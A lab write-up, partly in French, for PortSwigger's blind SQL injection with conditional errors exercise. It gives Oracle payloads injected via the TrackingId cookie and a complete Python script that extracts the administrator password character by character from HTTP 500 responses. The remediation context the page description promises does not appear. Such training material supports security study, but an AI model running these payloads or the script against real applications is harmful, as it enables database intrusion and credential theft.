---
description: >-
  Blind SQL Injection with Conditional Errors notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: database
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Blind SQL Injection with Conditional Errors

### Blind SQL Injection with Conditional Errors

{% embed url="https://portswigger.net/web-security/sql-injection/blind/lab-conditional-errors" %}

**Background:** the value of the `TrackingId` cookie is injected into an SQL query. The application does not return the result directly, but triggers a ** HTTP error 500** when SQL expression causes an exception (here `TO_CHAR(1/0)` on Oracle). We use this string:  if the condition is true → error 500, otherwise answer 200. The base contains a `users(username, password)` table. Objective: To extract the password from `administrator` and connect.

#### Principe Technique (rapide)

* The cookie contains an expression that forces an error if the condition is true, e.g. (Oracle):

{% code overflow="wrap" %}
```sql
' || (SELECT CASE WHEN <condition> THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator') || '
```
{% endcode %}

* If `<condition>` is true → request causes division by zero → application returns `500` → bit = 1. Otherwise `200` → bit = 0.
* Use `SUBSTR`/`LENGTH` to extract character by character.

#### Payloads Exemples (Oracle)

* Verify the existence of the user:

    ```sql
    ' || (SELECT CASE WHEN (SELECT 'a' FROM users WHERE username='administrator') = 'a' THEN TO_CHAR(1/0) ELSE '' END FROM dual) || '
    ```
*   Tester longueur = 20 :

    ```sql
    ' || (SELECT CASE WHEN (SELECT LENGTH(password) FROM users WHERE username='administrator') = 20 THEN TO_CHAR(1/0) ELSE '' END FROM dual) || '
    ```
* Test a character in position i:

    ```sql
    ' || (SELECT CASE WHEN (SELECT SUBSTR(password, i, 1) FROM users WHERE username='administrator') = 'X' THEN TO_CHAR(1/0) ELSE '' END FROM dual) || '
    ```

(`FROM dual` / structure can be adapted according to the request injected into the application.)

### Automated Script

```python
#!/usr/bin/env python3

import requests
import signal
import sys
import time
from string import ascii_letters, digits

# Ctrl+C propre
def def_handler(sig, frame):
    print("\nInterrompu. Sortie.\n")
    sys.exit(1)
signal.signal(signal.SIGINT, def_handler)

# --- Configuration ---
MAIN_URL = "https://0a8a00f80354f1b1803108ce00e700b6.web-security-academy.net/"
TRACKING_BASE = "HNDtc0c9ybTvqk9m"   # partie légitime du TrackingId
SESSION_VALUE = "ZXuQT8xMsrBLG8KFDqvrccJDGFe8Z6Ra"
TIMEOUT = 6
SLEEP_BETWEEN = 0.15
MAX_PW_LEN = 50           # longueur max à tester
ALPHABET = ascii_letters + digits + "!@#$%_-{}[]()"  # adapter si tu connais l'alphabet

HEADERS = {"User-Agent": "Mozilla/5.0"}

# --- Fonctions utilitaires ---
def send_payload(payload):
    cookies = {"TrackingId": payload, "Session": SESSION_VALUE}
    try:
        r = requests.get(MAIN_URL, cookies=cookies, headers=HEADERS,
                         timeout=TIMEOUT, allow_redirects=False, verify=True)
        return r.status_code
    except requests.exceptions.RequestException as e:
        print(f"[!] requête échouée: {e}")
        return None

def make_error_payload(condition_sql):
    """
    Construit le TrackingId complet pour Oracle:
    ex: TRACKING_BASE' || (SELECT CASE WHEN <cond> THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator') || '
    """
    # On encapsule la condition dans la sous-requête qui renvoie une ligne pour admin.
    payload = (f"{TRACKING_BASE}'|| (SELECT CASE WHEN ({condition_sql}) "
               f"THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator') ||'")
    return payload

# --- Etape 1: détecter longueur du password (optionnel mais utile) ---
def detect_length(max_len=MAX_PW_LEN):
    print("[*] Détection de la longueur du mot de passe...")
    for n in range(1, max_len + 1):
        cond = f"(SELECT LENGTH(password) FROM users WHERE username='administrator') = {n}"
        payload = make_error_payload(cond)
        code = send_payload(payload)
        if code == 500:
            print(f"[+] Longueur détectée: {n}")
            return n
        time.sleep(SLEEP_BETWEEN)
    print("[!] Aucune longueur détectée ≤ max_len; considérer augmenter max_len")
    return None

# --- Etape 2: extraction caractère par caractère ---
def extract_password(length=None):
    if length is None:
        length = detect_length()
        if length is None:
            # fallback: essayer positions jusqu'à échec
            length = MAX_PW_LEN

    password = ""
    print(f"[*] Extraction (longueur présumée = {length})")
    for pos in range(1, length + 1):
        found = False
        for ch in ALPHABET:
            # SUBSTR(password, pos, 1) = 'ch'
            cond = f"(SELECT SUBSTR(password, {pos}, 1) FROM users WHERE username='administrator') = '{ch}'"
            payload = make_error_payload(cond)
            code = send_payload(payload)
            if code == 500:
                password += ch
                print(f"[+] pos={pos} -> '{ch}' (password so far: {password})")
                found = True
                time.sleep(SLEEP_BETWEEN)
                break
            # courte pause entre essais
            time.sleep(0.01)
        if not found:
            print(f"[-] Aucun caractère trouvé à la position {pos} -> fin probable. Mot de passe: {password}")
            break
    return password

if __name__ == "__main__":
    # détecter longueur puis extraire
    detected_len = detect_length(max_len=30)   # ajuster max_len selon environnement
    recovered = extract_password(length=detected_len)
    print(f"\n[=] Mot de passe récupéré (partiel/estimé): {recovered}\n")
```

<figure><img src="../../.gitbook/assets/{3C0B8C0B-3EB1-47F4-BD9A-BB49DE8B3E9B}.png" alt=""><figcaption></figcaption></figure>
